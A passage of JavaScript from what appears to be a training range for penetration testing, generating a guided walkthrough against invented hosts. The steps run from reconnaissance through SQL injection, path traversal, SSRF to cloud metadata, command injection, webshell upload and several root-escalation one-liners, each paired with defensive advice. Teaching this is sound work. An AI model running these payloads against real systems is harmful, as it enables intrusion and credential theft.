      done: new Set((s && s.done) || []), rooted: !!(s && s.rooted)
    };
  }

  function walkSteps() {
    const i = walkInfo();
    const s = i.s || {};
    const H = i.base, ADMIN = i.adminPath, IP = i.ip || '10.10.10.5';
    const priv = WALK_PRIVESC[i.privesc] || WALK_PRIVESC['sudo-python'];
    const sec = i.sec || {};
    const hardLogin = sec.sqliLogin === false;
    const credFile = sec.credPath || sec.secretPath || (sec.leaks && sec.leaks[0] && sec.leaks[0].path) || '/.env';
    const loginPath = sec.loginPath || '/login';
    const email = s.adminLogin || ('admin@' + H.replace(/^https?:\/\//, ''));
    const pass = s.adminPass || '';
    const cookie = s.cookie && /adm_/.test(s.cookie) ? s.cookie : 'session=adm_…';
    const flagWeb = s.flagWeb || 'FLAG{…}';
    const flagRoot = s.flagRoot || 'FLAG{…}';
    const tier = sec.difficulty || s.difficulty || '';
    const leakPaths = Array.from(new Set(((sec.leaks || []).map(f => f.path).filter(Boolean)).concat([credFile]))).slice(0, 5);
    const steps = [];
    const add = (objective, title, text) => steps.push({ objective, title, lines: String(text).split('\n') });
    /* the range's own objective list decides which techniques this floor really has; older saves fall back to depth */
    const listed = id => !s.objectives || !s.objectives.length || s.objectives.some(o => o.id === id);
    const deep = id => id === 'lfi' ? i.depth > 1 : (id === 'backup' || id === 'ssrf') ? i.depth > 2 : id === 'cmdi' ? i.depth > 3 : true;
    const want = id => s.objectives && s.objectives.length ? listed(id) : deep(id);
    const state = objective => objective
      ? (i.done.has(objective)
        ? 'STATUS    [x] this objective is already ticked — the commands below are still the evidence trail to keep.'
        : 'STATUS    [ ] not ticked yet. The range ticks it only when the target really reaches that state.')
      : 'STATUS    optional: no objective to tick — try it if you want the extra finding.';
    const where = 'TARGET    ' + H + ' (' + IP + ') · floor ' + i.depth + (tier ? ' · ' + tier : '') +
      (i.privesc ? ' · privesc ' + i.privesc : '');

    add('', 'Scope first: what you may touch, and why that is the lesson', `GOAL      Know exactly what is in scope before you type a single command.
WHY       Every real engagement starts with scope, not with a scanner. "It is mine" and "I may test it" are different
          statements, and only one of them is signed. The habits you build here are the ones you will have later.
${where}
COMMANDS TO TRY
  targets                       the invented hosts in this range, and which one is the web app
  status                        every objective this floor holds you to, ticked or not
  libraries                     the pages your Browser holds, one target each (target <n> switches)
  depth                         the floor, its tier and the number of objectives
  map                           the campaign ladder: what each deeper floor adds
WHAT TO LOOK FOR
  · three hosts: a gateway (.1), the web app (${IP}) and a file server (.8). Only the web app is in scope.
  · the objective list starts at [ ] and ends at [x] as the range really observes each step.
  · "libraries" lists every page you imported; target <number> moves the engagement to another one.
IF IT DOESN'T WORK
  · Nothing open yet: type guide — it opens a range on your newest library and starts this ladder.
  · Wrong target: target <n|host> switches; reset-target rolls fresh secrets on the same floor.
TEACHES   Scope and rules of engagement, and the difference between discovery (what exists) and exploitation (what
          you are permitted to do about it).
DEFEND    Keep an asset inventory, and give a tester a scope naming hosts, windows and the one thing they must not
          touch. A tester who asks for that in writing is on your side.
${state('')}`);

    add('recon', 'First contact: what the box is running', `GOAL      Fingerprint the host before you touch the application.
WHY       Ports and banners decide everything after this: the framework, the language, the version, and which bug
          list to read first. Guessing burns the time window you were given. A scan is also evidence: it is the first
          thing a report cites, and the first thing a defender can compare against their own inventory.
${where}
COMMANDS TO TRY
  nmap -sV ${IP}                start here: open ports and service versions
  nmap -A ${IP}                 the same, plus default scripts, titles and OS guesses
  nmap -p- ${IP}                every port, if the short scan looks empty
  whatweb ${H}                  web server, framework, page title and cookies
  nikto -h ${H}                 common web findings, missing headers and exposed files
  curl -sI ${H}                 the headers alone (Server, Set-Cookie, CSP, X-Frame-Options)
  dig ${s.host || H.replace(/^https?:\/\//, '')}    the DNS answer this invented name gives
WHAT TO LOOK FOR
  · 22/tcp open ssh OpenSSH 8.9p1, 80/tcp open http nginx 1.18.0, 443/tcp open ssl/https nginx + PHP 8.2.12${i.depth > 1 ? '\n  · this deeper floor also exposes 3306/tcp mysql and 8080/tcp Tomcat in the full scan' : ''}
  · whatweb: nginx[1.18.0], PHP[8.2.12], X-Powered-By[PHP/8.2.12], Title[Welcome · ${s.brand || 'the site'}], Cookies[session]
  · nikto: a session cookie without HttpOnly; X-Frame-Options and Content-Security-Policy absent; ${ADMIN} answers 403;
    ${leakPaths.length ? 'a readable file at ' + leakPaths[0] + (leakPaths.length > 1 ? ' (and ' + leakPaths.slice(1).join(', ') + ')' : '') : 'no top-level config file is advertised'}
  · the gateway and files-01 answer too. They are scenery, not targets: writing about what you did NOT touch matters.
IF IT DOESN'T WORK
  · "Host seems down": nmap -Pn ${IP} — the range answers ICMP only when asked politely.
  · whatweb and nikto need a URL/host, not an IP with no scheme: whatweb http://${s.host || H.replace(/^https?:\/\//, '')}
  · A port you expected is missing: nmap -p- ${IP} scans all 65,535 instead of the default 1,000.
TEACHES   Fingerprinting, why version banners help an attacker, and which headers a site should be sending.
DEFEND    Strip version banners, set HttpOnly and Secure on session cookies, send CSP and X-Frame-Options, and patch
          or hide the framework version.
${state('recon')}`);

    add('paths', 'Content discovery: the pages nobody linked to', `GOAL      Find the routes that are not in the menu.
WHY       A site is not its navigation. Admin panels, upload endpoints, backups and debug routes are found by asking
          for them. This is also where a real tester starts to build the map the report needs. The interesting answer
          is not always 200: a 403 says "this exists and refuses you", which is a finding in itself.
${where}
COMMANDS TO TRY
  curl -s ${H}/robots.txt               what the site admits to, in its own words
  gobuster dir -u ${H}                  directory brute force (the range bundles a wordlist)
  ffuf -u ${H}/FUZZ -w words.txt        the same idea, with FUZZ where the word goes
  dirb ${H}                             another spelling of the same scan
  curl -s -o /dev/null ${H}${ADMIN}     ask for the staff route directly and read the status
  curl -s ${H}/sitemap.xml              a second map some sites hand out
WHAT TO LOOK FOR
  · robots.txt: /login, /account${sec.robotsLeaksAdmin ? ' and ' + ADMIN : ' (the staff route is deliberately left out)'}
  · the scan listing /index.html, /login, /guestbook, /profile, /account, /uploads, and ${ADMIN} with Status: 403
  · ${ADMIN} is the route to remember: it is unlinked, it exists, and it is refusing an anonymous request.
  · any other 200 that looks like a backup, config or debug page — note the path and its size.
IF IT DOESN'T WORK
  · gobuster with no wordlist: this range supplies one; on a real box add -w /usr/share/wordlists/dirb/common.txt
  · Everything 404s: check the scheme (http://) and that you are scanning ${H}, not the gateway.
  · The 403 is not a dead end. It becomes a 200 after the login objective — that is the next step.
TEACHES   Content discovery, and reading status codes as information: 404 = no such thing, 403 = it is there.
DEFEND    Do not rely on obscurity. Put authentication in front of admin routes, rate-limit directory brute force, and
          keep robots.txt free of anything you actually care about — it is a map you are handing out.
${state('paths')}`);

    add('login', hardLogin ? 'Broken authentication: the hardened login' : 'Broken authentication: the login builds a SQL string',
      `GOAL      Get a staff session, using whatever this site actually left exposed.
WHY       ${hardLogin
        ? 'This site uses parameterised queries, so the apostrophe that breaks the tutorial login is just a character here.\n          That is correct behaviour. The way in is somewhere else: a configuration file left in the web root, a developer\n          note or an old bundle. Reading it is reconnaissance, not an exploit — and it is the more common real-world\n          mistake, because a secret that ships once can never be un-shipped.'
        : 'The login glues your input straight into its SQL. If your input is SQL syntax, it becomes part of the query:\n          the password comparison stops being a check and becomes a suggestion. The range prints the query it is about\n          to run on a failed attempt — the vulnerability is visible in its own error message.'}
${where}
COMMANDS TO TRY
${hardLogin
        ? `  curl -s ${H}${credFile}
     the leaked file first: read it before you try to guess anything
  curl -s ${H}${credFile} | grep -i "admin\|pass\|secret"
     narrow the file down to the lines that matter
  curl -s "${H}${loginPath}?u=${email}&p=${pass || 'PASSWORD_FROM_THE_FILE'}"
     the sign-in with the staff account the file prints
  curl -s -X POST -d "u=${email}&p=${pass || 'PASSWORD_FROM_THE_FILE'}" ${H}${loginPath}
     the same sign-in as a form POST, if you prefer the way a browser sends it
  open ${H}${loginPath} in the Browser tab, then use the email and password by hand
PYTHON (the same sign-in, made from the Python sandbox)
  python3 -c "import requests; r = await requests.get('${loginPath}?u=${encodeURIComponent(email)}&p=${encodeURIComponent(pass || 'PASSWORD_FROM_THE_FILE')}'); print(r.status_code, r.reason)"
     requests reaches this range's fake server, so the session and the objective tick are the same`
        : `  curl "${H}${loginPath}?u=' OR 1=1-- &p=x"
     the manual bypass: close the quote, make the WHERE true, comment out the password check
  sqlmap -u "${H}${loginPath}?u=1&p=1" --batch --dump
     the same bug, automated: it prints the users table
  curl -s -X POST -d "u=admin'-- &p=x" ${H}${loginPath}
     the form-encoded version, for when the query string is filtered
  curl -s "${H}/api/search?q='"
     a second injection point, if this site exposes the search API
PYTHON (the same request, made from the Python sandbox)
  python3 -c "import requests; r = await requests.get('${loginPath}?u=%27+OR+1%3D1--+&p=x'); print(r.status_code, r.reason)"
     requests reaches this range's fake server, so the bypass, the cookie and the objective tick are identical`}
WHAT TO LOOK FOR
${hardLogin
        ? '  · the leaked file naming ADMIN_PATH, ADMIN_EMAIL and ADMIN_PASSWORD: ' + (leakPaths.length ? leakPaths.join(', ') : credFile) + '\n  · the email and password it prints are ' + email + ' and ' + (pass || '(read them from the file)') + '\n  · HTTP/1.1 302 Found, Location: /account and Set-Cookie: session=adm_… — a real staff session, without breaking SQL.\n  · sqlmap will say "does not appear to be injectable" on this target. That is the correct answer; do not force it.'
        : '  · HTTP/1.1 302 Found, Location: /account and Set-Cookie: session=adm_… — the app has signed you in as admin.\n  · sqlmap printing the users table with id, name, email, role and api_key: the finding and its evidence in one run.\n  · a SQL error before the bypass means the query is visible: read it and adjust the quote count.'}
IF IT DOESN'T WORK
  · The quote is eaten by the shell: use single quotes around the whole URL, or URL-encode it as %27.
  · "curl: (7) Failed to connect": the target is not ${H}; run targets and copy the web app exactly.
  · Hardened site: if ${credFile} is 404, try the other files in ${leakPaths.length ? leakPaths.join(', ') : 'robots.txt and the staff route'}.
  · Soft site: if the injection returns a 200 login page instead of 302, the query may use double quotes; try
    u=admin"-- &p=x, then fall back to sqlmap and read its payload list.
TEACHES   ${hardLogin
        ? 'Defence works: prepared statements stop the injection completely. The finding is the leaked artefact that hands\n          over the staff account anyway — the same outcome through a different, equally common mistake.'
        : 'Injection: data crossing into code. The apostrophe closes the quote, OR 1=1 makes the condition true for every\n          row, and -- comments out the password check. sqlmap is not magic; it is this, tried with many spellings.'}
DEFEND    Parameterised queries (prepared statements) for every statement, never string building. Validate and
          allowlist input. Log failed logins. Treat the sign-in as a security boundary, not a form. Keep configuration
          files out of the web root and rotate any credential that ever sat in one.
${state('login')}`);

    add('staff', 'Session trust: using the session you just obtained', `GOAL      Reach the page the session was supposed to protect, and capture the proof it leaks.
WHY       Authentication proved who you are. Authorisation decides what you may see — and this app never asks again:
          it trusts the cookie it minted from its own broken query. One request and the staff area answers. A staff
          page that renders secrets, API keys and user rows is the highest-value page on most small sites.
${where}
COMMANDS TO TRY
  curl -s ${H}${ADMIN}                          with the session your login stored
  curl -s -b "${cookie}" ${H}${ADMIN}           spell the cookie out, to see exactly what the server trusts
  curl -s -I ${H}${ADMIN}                       headers only: status and content type
  curl -s -b "session=guest" ${H}${ADMIN}       the same URL with a user cookie: expect 403
PYTHON (the same page, read from the sandbox)
  python3 -c "import requests; r = await requests.get('${ADMIN}'); print(r.status_code); print(r.text[-160:])"
WHAT TO LOOK FOR
  · 200 OK with the staff dashboard: user rows, their api_key values, and a "Deploy secret" block.
  · the deploy secret is this floor's web flag: ${flagWeb}
  · without a staff cookie the same URL answers 403 and tells you what it received — a badly behaved server, and a
    useful one.
  · submit the flag while it is on screen: solve ${flagWeb}
IF IT DOESN'T WORK
  · 403: the cookie was not carried (use -b) or it is still "session=guest" — do the login step again.
  · 302 to /login: the session expired or the site is hardened; sign in again with the credentials from the leak.
  · The page renders but the flag is empty: capture what it actually prints; that text is the evidence.
TEACHES   Broken access control, the number-one finding in real web assessments: the check is on the front end, the
          cookie is unsigned or long-lived, and every secret an admin needs is rendered into one page.
DEFEND    Authorise every request on the server (role, not just session), sign and rotate session cookies, give admin
          sessions a short life, and never render deploy secrets into a page.
${state('staff')}`);

    if (want('lfi')) add('lfi', 'Path traversal: make a download read outside its folder', `GOAL      Use a helpful download endpoint to read a file you were never meant to read.
WHY       The file name comes from the query string and is joined onto a base directory. ../ walks back out of that
          directory, so the server will read anything its own user can read — including its configuration. The number
          of ../ segments is not magic: keep adding until you reach the root, then walk down.
${where}
COMMANDS TO TRY
  curl -s "${H}/download?file=../../../../etc/passwd"                 first proof: a file every Linux box has
  curl -s "${H}/download?file=../../../../var/www/config.php"         the app's own config, with its passwords
  curl -s "${H}/download?file=../../../../home/maint/.bash_history"   the admin's habits, often the privesc clue
  curl -s "${H}/download?file=../../../../etc/nginx/nginx.conf"       the web server's root and limits
  curl -s "${H}/download?file=....//....//etc/passwd"                 a filter bypass, if plain ../ is stripped
PYTHON (the same read, from the sandbox)
  python3 -c "import requests; r = await requests.get('/download?file=../../../../etc/passwd'); print(r.text[:160])"
WHAT TO LOOK FOR
  · /etc/passwd: root, www-data and maint — and a shell for maint, which means a human logs in.
  · config.php: $DB_PASS=…Pg!, a deploy key sk_live_…, and the admin hash 5f4dcc3b5aa765d61d8327deb882cf99.
  · .bash_history: "sudo -l", "psql -U web", "sudo /usr/bin/python3 /opt/backup.py" — the routine that gives root.
  · /root/flag.txt answers 403 with an open_basedir message: the one boundary that held. That contrast is the lesson.
IF IT DOESN'T WORK
  · 404: count the directories. From /var/www, four ../ reach /. Try five, then six.
  · The server strips ../: try ....//....//, ..%2f..%2f, or an absolute path in the parameter.
  · The file is binary: pipe it through strings, or ask for a text file instead.
TEACHES   Path traversal: a download link is a file-read primitive. And a reminder that the fix is one canonical path
          check, not a list of "bad" strings.
DEFEND    Resolve the requested name against a fixed base, reject anything that escapes it (realpath + prefix test),
          store downloads outside the app, and run the web user with no access to /etc or /root.
${state('lfi')}`);

    if (want('backup')) add('backup', 'Secrets in artefacts: the leaked backup', `GOAL      Find a copy of the site left where anyone can download it, and read the secrets out of it.
WHY       .zip, .git, .env, editor swap files and "site-backup-final" folders are the application's own source and
          secrets handed out as static files. Nothing needs exploiting: the secrets are simply published. This is how
          a web finding becomes an account takeover or a forged session.
${where}
COMMANDS TO TRY
  curl -o backup.zip ${H}/backup.zip             save the archive into this shell
  ls -l backup.zip                               prove it is really on your disk
  unzip -l backup.zip                            list the entries without extracting
  unzip -p backup.zip app/.env                   print one entry: the environment file
  unzip -p backup.zip app/config.php             print the JWT secret and the admin path
  strings backup.zip | grep -i "secret\\|pass\\|admin"    scan the raw bytes when unzip is not available
  cat backup.zip | head -c 400                   if it is not a real zip, read what it actually is
WHAT TO LOOK FOR
  · entries app/.env, app/config.php, app/routes.php, db/schema.sql and README.md.
  · app/.env: DB_PASSWORD=…Pg!, ADMIN_HASH=5f4dcc…, JWT_SECRET=…jwt
  · app/config.php: $ADMIN_PATH='${ADMIN}', and a TODO saying the archive should have been moved out of the web root.
  · db/schema.sql: the users table and the admin hash. Crack it with  john <hash>  or  hashcat -m 0 <hash>  —
    the range's joke password is "password", which is exactly the finding.
IF IT DOESN'T WORK
  · 403: the archive lives behind the staff session. Finish the login and staff steps, then retry with -b.
  · 404: try ${H}${ADMIN}/backup.zip and ${H}/backup.tar.gz.
  · unzip says "cannot find zipfile": the download saved nothing (check the URL) or the file is an HTML error page.
TEACHES   Artefacts as leaks — and why a secret that ever shipped can never be un-shipped.
DEFEND    Never publish build output or backups; keep .git and .env outside the webroot; rotate every secret that was
          ever in one; add a deployment check that fails on archive files in the webroot.
${state('backup')}`);

    if (want('ssrf')) add('ssrf', 'SSRF: make the server fetch something you cannot reach', `GOAL      Make the server request an address from inside its own network.
WHY       /fetch takes a URL and requests it for you. From where the server sits, 169.254.169.254 is the cloud metadata
          service: instance identity, role name and temporary credentials. A web bug becomes cloud access, and the
          request comes from an address the cloud trusts.
${where}
COMMANDS TO TRY
  curl -s "${H}/fetch?url=http://169.254.169.254/latest/meta-data/"
  curl -s "${H}/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
  curl -s "${H}/fetch?url=http://127.0.0.1:3306/"        prove it can reach a local service, not just the internet
  curl -s "${H}/fetch?url=file:///var/www/config.php"    the same primitive, reading a local file
PYTHON (the same fetch, from the sandbox)
  python3 -c "import requests; r = await requests.get('/fetch?url=http://169.254.169.254/latest/meta-data/'); print(r.text[:200])"
WHAT TO LOOK FOR
  · JSON naming the instance id, the role and an access-key id — the material that leads to the rest of the cloud.
  · a database banner from 127.0.0.1:3306, proving the request really came from inside.
  · file:// returning the config file: the fetcher did not restrict the scheme.
IF IT DOESN'T WORK
  · 400/404: URL-encode the nested URL (:// becomes %3A%2F%2F) if the server parses it strictly.
  · The metadata root is empty: try /latest/meta-data/iam/security-credentials/ and /latest/user-data/.
  · Blocked by an allowlist: note it as a defended control, and try a hostname the allowlist does contain.
TEACHES   SSRF, and why "block localhost" is not an allowlist. The dangerous addresses are the ones the server can reach
          and you cannot.
DEFEND    Allowlist outbound destinations, block link-local ranges, require IMDSv2, and give the instance the smallest
          role that still works.
${state('ssrf')}`);

    if (want('cmdi')) add('cmdi', 'Command injection: a field that was meant to hold a hostname', `GOAL      Run your own command through the ping tool.
WHY       The endpoint shells out: ping <host>. A semicolon ends the ping and starts your command, which the server
          runs as the web user. No upload, no exploit code — just punctuation. The browser was never the protection;
          the semicolon only has to survive URL encoding.
${where}
COMMANDS TO TRY
  curl -s "${H}/ping?host=127.0.0.1%3Bid"                       %3B is a semicolon: run id after the ping
  curl -s "${H}/ping?host=127.0.0.1%3Bcat%20/var/www/config.php" read the config with the same primitive
  curl -s "${H}/ping?host=127.0.0.1%7Cid"                       a pipe works too, when ; is filtered
  curl -s "${H}/ping?host=127.0.0.1%3Bwhoami%3Bhostname"        two commands, one request
PYTHON (the same injection, from the sandbox)
  python3 -c "import requests; r = await requests.get('/ping?host=127.0.0.1%3Bid'); print(r.text[-120:])"
WHAT TO LOOK FOR
  · the normal ping transcript followed by uid=33(www-data) gid=33(www-data) — command execution as the web user.
  · the config file with $DB_PASS, the deploy key and the admin hash.
  · the response time barely changes: this range answers instantly, a real ping would take seconds.
IF IT DOESN'T WORK
  · Encode the separator: ; is %3B, | is %7C, space is %20, & is %26. Quote the whole URL in the shell.
  · The output is empty: try 127.0.0.1;id without the space, or use $(id) if the field allows it.
  · Still nothing: the endpoint may pass an argument list rather than a shell string. Note the defence and move on.
TEACHES   OS command injection, and the difference between a shell string and an argument list.
DEFEND    Never call a shell from an application: pass an argument array (execFile/spawn with shell:false), validate
          the host with a real parser, and run the service in a container that holds nothing it does not need.
${state('cmdi')}`);

    add('upload', 'Unrestricted upload: turn a file into code', `GOAL      Get a file of your own onto the server, in a place it will run.
WHY       The endpoint checks that the name ends in .php and stores it under the webroot. A file the server executes,
          in a directory it serves, is a webshell: a page whose parameters are commands. This is the shortest path
          from a web page to a shell, and the reason upload directories are treated as hostile ground.
${where}
COMMANDS TO TRY
  curl -X POST "${H}/upload?file=shell.php"
     create the webshell entry this range stores (it has no multipart parser, so -F would send nothing)
  curl -s "${H}/uploads/shell.php?cmd=id"
     call the webshell with a command, once it exists
  curl -s "${H}/uploads/shell.php?cmd=cat%20/var/www/config.php"
     the same page, reading the config
  python3 -c "import requests; r = await requests.post('/upload?file=shell.php'); print(r.status_code, r.text)"
     the upload from Python: the same 201 and the same /uploads/shell.php
  shell
     the range's own webshell, which is easier to explore than one command per URL
WHAT TO LOOK FOR
  · 201 Created with {"stored":"/uploads/shell.php"} — a file you control, where the web server will run it.
  · the uploads listing now contains shell.php (ls /var/www/uploads in the box, or curl /uploads).
  · the page executing the cmd parameter without sanitising it.
IF IT DOESN'T WORK
  · -F was used: this server has no multipart parser, so use the ?file= form above; it is the one it accepts.
  · 403: uploads may require the staff session first; finish login, then retry with -b.
  · 404 on the uploaded file: the stored path is in the JSON response — use exactly that path.
TEACHES   Unrestricted file upload to remote code execution. Note what the check got wrong: it validated the *name*,
          not the content, and it stored the file where execution is possible.
DEFEND    Validate type by content (magic bytes), rename and store uploads outside the webroot, serve them through a
          handler that sets Content-Disposition, and disable execution in the uploads directory.
${state('upload')}`);

    add('shell', 'The foothold: a session on the box as www-data', `GOAL      Use the webshell to look around the host the way an attacker would — and the way a defender must imagine.
WHY       The webshell is code execution as the web user. From here configuration, history and secrets are readable,
          and this is where a real engagement spends most of its hours. The point is not to run one clever command:
          it is to build a picture of the host that the report can describe.
${where}
COMMANDS TO TRY
  shell                                  drop into the box (prompt becomes www-data@…)
  id                                     who you are, and which groups you have
  ls -la /                               the root of the filesystem, including the flag file
  cat /flag                              the web-user flag: ${String(flagRoot).replace('root_', 'www_')}
  cat /var/www/config.php                database password, deploy key, admin hash
  cat /home/maint/.bash_history          the admin's own commands — the privesc clue
  sudo -l                                what this account may run as root (read the output closely)
  find / -perm -4000 2>/dev/null         SUID binaries: the second privesc clue
  crontab -l                             scheduled jobs: the third clue
  id ; groups                            groups again, after you have read the clues
  ps aux ; ss -tulpn                     what is running and what is listening
  exit                                   leave the box, back to kali@pentest
WHAT TO LOOK FOR
  · uid=33(www-data) gid=33(www-data) groups=33(www-data)${i.privesc === 'docker-group' ? ',999(docker)' : ''}
  · / holding var, etc, home, root, tmp and flag.
  · a www_ flag (a placeholder for whatever the business actually cares about) — submit it with solve <flag>.
  · database credentials, an API key, and a history file naming the commands the box's admin ran.
  · the privesc clue for THIS target: ${priv.tell}
IF IT DOESN'T WORK
  · "shell: command not found": you are already inside a remote session — type exit once, then shell.
  · cat /root/flag.txt is permission denied: that is correct until root. The www_ flag at /flag is the one this step owns.
  · The shell prompt does not change: the range is still in local mode; run shell and check the prompt line.
TEACHES   A foothold, and why the valuable data on a server is configuration and habit, not the trophy file.
DEFEND    Give the service account the least privilege it needs, keep secrets out of the webroot, disable shell history
          for service users, and alert on uploads that are immediately followed by command execution.
${state('shell')}`);

    /* the privesc block is the one part that differs per target: print the commands this exact box accepts */
    const rootPlan = (() => {
      switch (i.privesc) {
        case 'suid-find': return {
          tell: 'sudo -l shows (root) NOPASSWD: /usr/bin/apt-get, and apt-get runs maintainer scripts as root. A SUID\n          binary (/opt/backup-tool) is the second route: either one is enough.',
          enum: '  sudo -l                                   apt-get is allowed without a password\n  find / -perm -4000 2>/dev/null            /opt/backup-tool stands out from passwd, sudo and find\n  ls -l /opt/backup-tool                    the SUID bit, owned by root',
          run: '  sudo apt-get update                       the NOPASSWD package manager runs its scripts as root\n  find / -perm -4000 -exec /bin/sh -p \\;    the SUID route: a root shell from the odd binary',
          flag: '  cat /root/flag.txt'
        };
        case 'writable-cron': return {
          tell: 'crontab -l shows /opt/backup.sh run by root every minute — and the file is world-writable.',
          enum: '  crontab -l                                the minute-by-minute job\n  ls -l /opt/backup.sh                      world-writable, owned by root\n  cat /opt/backup.sh                        what root will execute',
          run: '  echo "chmod +s /bin/bash" > /opt/backup.sh     plant your line in root\'s script\n  wait                                           let the next minute arrive\n  ls -l /bin/bash                                the SUID bit appears\n  /bin/bash -p                                   a root shell',
          flag: '  cat /root/flag.txt'
        };
        case 'docker-group': return {
          tell: 'id shows the account is in the docker group, and docker group membership is host root by design.',
          enum: '  id                                        look for 999(docker)\n  groups                                    docker beside www-data\n  docker ps                                 the engine answers without sudo',
          run: '  docker run -v /:/mnt alpine chroot /mnt /bin/sh    mount the host and become its root\n  whoami                                           inside the container: root',
          flag: '  cat /root/flag.txt'
        };
        case 'ssh-key': return {
          tell: 'the maint user left a private SSH key in /home/maint/.ssh/id_rsa, and root accepts it.',
          enum: '  ls -la /home/maint/.ssh                   the key is readable\n  cat /home/maint/.ssh/id_rsa               copy it into a file you control',
          run: '  cat /home/maint/.ssh/id_rsa > /tmp/maint.key\n  chmod 600 /tmp/maint.key\n  ssh -i /tmp/maint.key root@localhost       the key is root\'s, so the login is root\'s',
          flag: '  cat /root/flag.txt'
        };
        default: return {
          tell: 'sudo -l shows (ALL) NOPASSWD: /usr/bin/python3 — a whole interpreter, for anyone, without a password.',
          enum: '  sudo -l                                   the NOPASSWD line is the finding\n  id                                        you are www-data, not root (yet)',
          run: '  sudo /usr/bin/python3 -c "import os; os.setuid(0); os.system(\'/bin/sh\')"\n     the interpreter runs as root and hands you a shell',
          flag: '  cat /root/flag.txt'
        };
      }
    })();

    add('', 'Privilege escalation: find what the admin did for convenience', `GOAL      Find the misconfiguration that turns www-data into root.
WHY       In ranges and in real life, root is rarely "exploited": it is granted by something someone set up to make
          their day easier. You are looking for what your account may run, what runs as root and is writable, and
          which groups you are in. Method first, exploit second. Every one of those checks is cheap; guessing is not.
${where}
COMMANDS TO TRY (run these inside the shell, after the shell step)
${rootPlan.enum}
  cat /home/maint/.bash_history             the admin's habits, if you have not read them yet
  linpeas.sh                                a summary of all of the above, in one invented report
WHAT TO LOOK FOR
  · ${rootPlan.tell}
  · a group you should not be in, a NOPASSWD entry for a program that can run commands, a SUID binary that is not a
    standard system tool, or a root-owned script you can write to.
  · exactly one of these will be the live path on this floor; the others are the decoys a real host also has.
IF IT DOESN'T WORK
  · You are in kali@pentest, not on the box: type shell first, then id.
  · sudo -l asks for a password: you are not the web user; check whoami and re-enter the shell.
  · Nothing looks writable: look again at the output of find / -writable and at crontab -l as a pair.
TEACHES   Enumeration beats exploitation: almost all privilege escalation is a permissions bug. Read output carefully —
          NOPASSWD, the SUID bit, a world-writable script that root runs, or a group you should not be in.
DEFEND    No NOPASSWD for interpreters or package managers, no world-writable files executed by root, no docker group
          for web users, and review sudoers and cron as security code with an owner and a test.
${state('')}`);

    add('root', 'Root: the end of the chain, and the place to stop', `GOAL      Take root, prove it with one command, and stop touching the box.
WHY       The chain is the lesson, not the trophy. In a real engagement you take root, capture the smallest piece of
          evidence that proves it, and write it up — you do not keep exploring a client's host. The proof is a single
          command whose output could only come from root.
${where}
COMMANDS TO TRY (inside the shell)
${rootPlan.run}
${rootPlan.flag}                                  the root-only flag for this floor
  id                                                uid=0(root) gid=0(root) groups=0(root) — the proof
WHAT TO LOOK FOR
  · uid=0(root) gid=0(root) groups=0(root)      — root, from the exact path you found in the previous step.
  · ${flagRoot}                                  — the root flag. Submit it: solve ${flagRoot}
  · the range's last objective ticks. That tick is the only "done" that counts.
IF IT DOESN'T WORK
  · Permission denied after sudo: the binary is not the NOPASSWD one; copy the command from sudo -l exactly.
  · The cron route needs a minute: run wait (or sleep 60) after writing the file, then check ls -l /bin/bash.
  · The docker route says permission denied: you are not on the box; type shell first, then id | grep docker.
  · ssh asks for a password: use -i with the key file you saved, and chmod 600 it first.
TEACHES   Impact: the same upload bug plus one convenience setting is total control of the host. This is the line that
          turns a finding into an incident.
DEFEND    Everything from the previous step, plus: remove the convenience setting today, alert on privilege changes,
          and rotate every secret the box ever held.
${state('root')}`);

    add('', 'Optional findings: the exploits that are not on the objective list', `GOAL      Collect the extra findings a thorough tester would also report, without needing them to finish the floor.
WHY       A range holds you to a fixed list so it can score you. A real site has more: objects you can read by number,
          an API with no authentication, a git directory, a reflected parameter, a stored comment. Looking for them is
          the difference between completing the exercise and doing the job.
${where}
COMMANDS TO TRY
  curl -s "${H}/profile?id=1"                     IDOR: read the admin record by changing the number
  curl -s "${H}/profile?id=2"                     the same route, another user: compare the two answers
  curl -s "${H}/api/users"                        an API that answers without a session, when the site has one${sec.openUsersApi ? ' (this one does)' : ''}
  curl -s "${H}/api/orders/1"                     an object reference with no ownership check${sec.openIdor ? ' (this one does)' : ''}
  curl -s "${H}/api/search?q=%27"                 a search API that leaks a SQL error${sec.sqliSearch ? ' (this one does)' : ''}
  curl -s "${H}/.git/config"                      an exposed git directory; look for a deploy URL and token${i.depth > 4 ? ' (this floor exposes one)' : ' (deeper floors expose one)'}
  curl -s "${H}/guestbook"                        stored comments: try posting a <script> in a browser tab
  nikto -h ${H}                                   reread its list and pick one finding to verify by hand
WHAT TO LOOK FOR
  · JSON for admin (id 1) and guest (id 2): names, emails, roles and API keys, with no session at all.
  · /api/users returning an array instead of 401; /api/orders/1 returning another user's order.
  · .git/config with a remote URL containing deploy:<token>@ — a credential in a static file.
  · a comment that runs script in the guestbook page when a browser renders it.
IF IT DOESN'T WORK
  · 401/403: the finding is the missing authorisation, but this site may require a session first. Retry with -b.
  · 404: the feature is not on this floor. Deeper floors add it; do not invent evidence.
  · Each finding is optional. Note it with  note <text>  and include it in report, but do not trade the core chain for it.
TEACHES   Breadth after depth: once the chain is done, sweep the surface. A report with six small findings and one
          critical chain is worth more than a trophy with no context.
DEFEND    Authorise every object, authenticate every API, keep .git out of the webroot, encode output, and test the
          boring routes as carefully as the login.
${state('')}`);

    add('', 'The report: turn the chain into something that gets fixed', `GOAL      Write up the engagement so a client can act on it.
WHY       Findings without evidence are opinions, and findings without fixes are homework. The report is the actual
          deliverable; the shell was only how you collected evidence. A good entry has the request, the response, the
          impact in business words, the fix, and the test that proves the fix closed it.
${where}
COMMANDS TO TRY
  loot                                   every secret you lifted, with the values
  note login bypass in ${loginPath}, staff page ${ADMIN} leaks the deploy secret
  note upload at /upload stores a PHP webshell under /uploads
  note root via ${i.privesc}; ${flagRoot} captured
  report                                 one entry per objective: severity, evidence and fix
  status                                 every objective, ticked or not
  solve ${flagWeb}                        bank the web flag
  solve ${flagRoot}                       bank the root flag
WHAT TO LOOK FOR
  · every secret you took, listed with its value; your notes kept with the engagement.
  · report: an entry for each finding, with severity, the request/response evidence, and the fix.
  · status: every objective [x]. If one is still [ ], the range is telling you the chain is not finished.
IF IT DOESN'T WORK
  · A note with spaces needs no quotes; a note with a newline stops at the first line.
  · report is empty: objectives are what populate it; finish the chain first.
  · next refuses: status names the remaining objective. hint gives its exact command.
TEACHES   Reporting: one entry per finding with title, severity, affected host, evidence, impact, fix and retest. Then
          the retest.
DEFEND    For each finding above, name the fix, the owner and the test that proves it is closed. Two findings here are
